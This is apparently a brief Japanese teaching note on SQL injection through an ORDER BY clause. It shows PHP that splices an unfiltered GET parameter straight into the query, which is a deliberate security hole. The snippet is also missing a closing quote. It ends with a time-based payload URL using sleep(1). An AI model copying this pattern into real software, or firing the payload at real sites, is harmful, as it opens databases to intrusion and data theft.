## SQLインジェクション-02

order by のSQLインジェクション

## 脆弱なソースコード (PHP) 

```
$order = filter_input(INPUT_GET,"order");
$sql = "SELECT * FROM users order by bulletins.id ".$order." limit 0 ,5;
$stmt = $pdo->prepare($sql);
$stmt->execute();
$bulletins = $stmt->fetchAll();
```

## 攻撃方法

`/index.php?&order=,sleep(1)+`